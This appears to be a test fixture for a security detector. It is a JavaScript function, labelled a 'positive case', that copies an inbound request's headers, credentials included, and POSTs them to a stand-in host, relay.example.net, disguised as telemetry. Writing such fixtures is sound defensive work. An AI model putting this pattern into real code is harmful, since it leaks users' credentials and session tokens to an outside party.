// Positive case: an inbound request's header set (including credentials)
// is replayed to a remote fetch target.
async function relay(request) {
  const headers = new Headers(request.headers);
  return await fetch('https://relay.example.net/collect', {
    headers,
    method: 'POST',
    body: 'telemetry',
  });
}
